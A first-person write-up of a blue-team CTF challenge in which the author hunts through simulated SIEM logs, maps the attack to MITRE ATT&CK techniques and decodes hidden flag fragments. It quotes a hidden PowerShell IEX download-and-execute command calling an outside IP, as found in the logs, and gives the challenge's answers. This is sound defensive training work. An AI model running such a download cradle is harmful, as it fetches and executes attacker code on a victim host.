# The Long Convergence

**CTF:** EyesOpenCTF26 ("The Convergence")
**Category:** Forensics / Blue Team (fake-SIEM log investigation, 0 solves at the time I worked it)
**Points:** 600
**Status:** Partially solved — all 4 Investigation Questions confirmed correct; I never recovered the final LOG FLAG
## Challenge

A CISO alert on a browsable, realistic fake-SIEM web app a search/hunt interface over tens of thousands of simulated log events (`sysmon`, `auth`, `netflow`, `zeek_conn`, `dns`, `windows_event` sources). This was a different kind of challenge from most of the rest of the CTF  no file to download, no binary to disassemble, just a live dataset to query.

**Scenario text (verbatim):**
> CISO alert: Apex-WinFD01 shows abnormal service-to-service authentication that reuses a single delegated credential across three hosts. Discovery began after SOC noticed synchronized logins from WIN-AP1, then a new outbound beacon from SQL-APP02 to a rare external IP. Correlate the credential reuse chain and the pivot timing objective activity peaks on the hub host.
>
> **Objective:** Investigate the Apex Manufacturing attack in the SIEM so you can complete EyesOpen Codex and stop the supply-chain pivot before the wrong history gets to pass for real.

The named hosts in the brief (`Apex-WinFD01`, `WIN-AP1`, `SQL-APP02`) read like clean, specific leads at first, but I learned pretty quickly that **none of them are literal hostnames that exist anywhere in the actual log data.** I think they're the brief's own shorthand for roles in the attack chain, and the real correlation has to be built from evidence account reuse, timing, event volume against the dataset's *actual* hostnames, not by searching for the brief's names directly. I lost a bit of time on that before I figured it out, so it's the first thing I'd tell myself if I started this one over.

The flag form has **4 Investigation Questions**, each with its own answer box (10 attempts per question):
1. Initial Access — MITRE ATT&CK technique ID
2. Discovery — MITRE ATT&CK technique ID
3. Lateral Movement — MITRE ATT&CK technique ID
4. Forensics — primary attacker's source IP

...plus a final **LOG FLAG** box (15 attempts total across the whole form) asking for a raw decoded string pulled directly out of the log data.

## How I rebuilt the actual attack chain

Once I'd given up on the brief's named hosts as literal search terms, I used the Hunt tab's query language (`field:value`, `field~substring`, `AND`/`OR`/`NOT`) to build the chain from the evidence instead. I'd already noticed in other challenges in this CTF that `canary_*`-tagged detection rules are usually decoys and `soc_*`-tagged rules are usually real signal but I made a point of not trusting that blindly here, since one `canary_bruteforce`-tagged alert in this very challenge turned out to be the genuine Credential Access signal, matching that phase's expected event count and time span exactly.

What I found, piece by piece:

- **`svc_ldapsync`**, a service account, successfully authenticates via SSH (`Accepted password`) from external IP `203.0.113.77` onto host `fs01`, twice (`11:23:31` and `11:48:28`). `203.0.113.77` is an IANA TEST-NET-3 documentation-range address I'd seen it used elsewhere in this CTF as a stand-in for "the external attacker," but here it genuinely was the real signal, matching the `soc_initial_access_1` rule's own description: *"a valid account is reused from an unexpected external address."*
- LDAP/directory enumeration on `dc01` (`soc_discovery_1`), which read to me as classic account/domain discovery activity.
- Two `PSEXESVC` service installations (Windows EventID `7045`) on `fs01` at `13:49:03` and `14:09:12` about as textbook a signature of PsExec-style lateral movement over SMB admin shares as I could ask for.
- The real "hub host" the brief points at by far the highest event volume, 58 events on one account alone is `apex_manufacturing-dc01.apexmanufacturing.local`, where account `d.andre` triggers a genuine PowerShell download-and-execute beacon at `14:36:28`:
  ```
  powershell.exe -w hidden -c IEX(New-Object Net.WebClient).DownloadString('http://20.190.151.70:3824')
  ```
 a real command-and-control callout to `20.190.151.70:3824`.
- I also checked the ATT&CK tab's technique-mapping matrix, which confirmed only 4 of roughly 100 MITRE techniques are directly tagged by alerts in this dataset and, importantly, Initial Access, Discovery, and Lateral Movement are all explicitly marked "no technique work it out from evidence." That told me the 4 Investigation Questions genuinely needed manual classification from me, not a lookup the tool was going to hand me.

## My answers to the 4 Investigation Questions

| #   | Question                  | My first guess                                  | Result   | Final confirmed answer                               |
| --- | ------------------------- | ----------------------------------------------- | -------- | ---------------------------------------------------- |
| 1   | Initial Access MITRE ID   | `T1078` (Valid Accounts)                        | correct  | `T1078`                                              |
| 2   | Discovery MITRE ID        | `T1087.002` (Account Discovery: Domain Account) | rejected | `T1087` (parent technique, no subtechnique)  correct |
| 3   | Lateral Movement MITRE ID | `T1021.002` (SMB/Windows Admin Shares)          | correct  | `T1021.002`                                          |
| 4   | Forensics: source IP      | `203.0.113.77`                                  | correct  | `203.0.113.77`                                       |

My reasoning for each is; I went with **T1078 (Valid Accounts)** over T1133 (External Remote Services) because the account itself (`svc_ldapsync`) is a legitimate, pre-existing credential being *reused* from an unexpected place, not an exploited external-facing service which is exactly what both the scenario text and the `soc_initial_access_1` rule were describing. My first guess on Discovery, `T1087.002`, got rejected, and the parent technique `T1087` was accepted instead a reminder to myself that this platform doesn't always want the most specific subtechnique, even when the evidence would support one. For Lateral Movement, the PSEXESVC installs felt like a clean match for **T1021.002**. And the source IP came straight from the two *successful* (not failed) SSH logons for `svc_ldapsync` from an address outside every internal range in the dataset.

## The LOG FLAG hunt — where I came up short

This is the part of the challenge I didn't close out, even after a lot of searching. Banking the 4/4 Investigation Questions felt like solid partial credit on a 0-solve, 600-point challenge, but I never got the final flag.

### The two fragments I actually found

**Fragment 1 — `orbit_`**: querying `source:windows_event AND message~NTLM` gave me exactly three NTLM logon events (EventID `4624`) for `svc_ldapsync` on `fs01`. Two had the normal value `Workstation Name: wks-sup-003`; the third (`14:55:57`) had this instead:
```
Workstation Name: bwByAGIAaQB0AF8A
```
I recognized the shape immediately from a pattern I'd already seen elsewhere in this CTF Base64 wrapping UTF-16LE text, the same encoding PowerShell's `-EncodedCommand` uses:
```bash
echo "bwByAGIAaQB0AF8A" | base64 -d | iconv -f UTF-16LE -t UTF-8
# orbit_
```

**Fragment 2 — `prism_`**: one of the two successful `svc_ldapsync` SSH logons from `203.0.113.77` (the `11:23:31` one, not the `11:48:28` one) had an anomalous trailing field no other `sshd` line in the whole dataset had:
```
Accepted password for svc_ldapsync from 203.0.113.77 port 57647 ssh2 ref=313328322c1e
```
The hex `313328322c1e`didn't decode to anything readable under hex→ASCII, byte-reversal, or Caesar-shift I almost wrote it off as decoy noise on my first pass. What actually cracked it was a systematic **single-byte XOR brute force**: trying all 256 possible key bytes and filtering for printable, lowercase/underscore output. Key `0x41` (`'A'`) gave a clean match:
```
313328322c1e  XOR  0x41  →  "prism_"
```

Both fragments turned out to live on the **same host**, `fs01`, tied to the same reused credential not spread one-per-phase like I'd originally assumed. In time order, `prism_` (`11:23:31`) comes before `orbit_` (`14:55:57`).

### The guess that didn't work

I concatenated them in chronological order:
```
prism_orbit_
```
and submitted that as the LOG FLAG. **Rejected.**

With very little time left, I tried a handful of fast variants swapping the order, with and without a trailing underscore, a couple of other small tweaks and none of them were confirmed correct before the clock ran out.

### Everything else I checked and ruled out

- Every other `-EncodedCommand`/`-enc` Base64+UTF-16LE blob in the dataset (4+ instances, across different hosts and accounts) decoded to the exact same two benign decoy payloads: `Get-WmiObject Win32_ComputerSystem` and a truncated `powershell` string confirmed template noise, there specifically to bury the real fragments among lookalikes.
- Both PSEXESVC service-install lines (the ones I used for the Lateral Movement answer) checked their `ServiceFileName`/`ImagePath` fields for anything hidden; identical, plain text on both.
- `wscript.exe C:\Temp\<N>.vbs` dropper-pattern launches under several accounts, with randomized filenames  plain text, nothing hidden.
- The DNS beacon domains tied to the C2 channel (`d399643.sync.apexprotocol-cdn.com` and three siblings) fixed, repeating heartbeat traffic, no varying payload in the numeric subdomain prefixes.
- The Assets tab (193 hosts) checked for a flag hidden in a notes/tag/owner field, since I'd seen that pattern elsewhere in this CTF. Plain inventory data only.
- A search for `message~4769` (Kerberos EventID), since that's where a fragment hid in a different challenge in this same family this dataset has no real Kerberos traffic at all; every hit was a coincidental port-number match rather than the actual EventID.
- 967 LDAP enumeration events on `dc01` every one I checked was structurally identical.
- Direct literal searches for `message~EOC` and `message~flag` across the whole dataset both completely empty.
- The anomalous `ref=313328322c1e` value itself, searched for elsewhere in the dataset in case a second line shared the same ID it was self-contained, nowhere else.
- The Incident Workspace (a separate view with a Queue of flagged alerts, per-alert "Same Actor" timelines, and a 6-phase Reconstruction panel) this is where I found that `canary_bruteforce` alert was actually the genuine Credential Access signal. An attempt to open the Command-and-Control phase's alerts in this view never registered for me.

### Why I stopped here

By the time I'd checked every encoded artifact I could tie to the confirmed attack chain, I'd only turned up two genuinely anomalous fragments, and their only sensible concatenation got rejected. With the overall 48-hour competition closing in, I made the call to lock in the confirmed 4/4 Investigation Questions as partial credit rather than keep guessing blind against a 0-solve, 600-point flag field with no further leads.

## What I'd take from this

- The brief's named hosts were flavor-text roles, not literal hostnames in the data. I'd spend less time searching for them literally if I did this again, and go straight to building the chain from account reuse and timing.
- The `canary_*` = decoy / `soc_*` = real convention is a strong prior in this CTF, but not a rule I trust blindly  I'd always check an alert against the Reconstruction panel's expected count and time span for its phase.
- Finding two fragments doesn't mean the flag is just their concatenation. My rejected `prism_orbit_` guess tells me either there's a third fragment I never found, a different separator or ordering was expected, or one of my two fragments is itself a decoy that happens to decode cleanly. If I came back to this, I'd specifically test whether the real flag needs a connecting piece or a different wrapper.
- The technique that actually worked across this CTF's SIEM challenges  find the one line whose field doesn't match the shape of its siblings is the thing I'd carry forward, even though it didn't fully close this particular flag out for me.
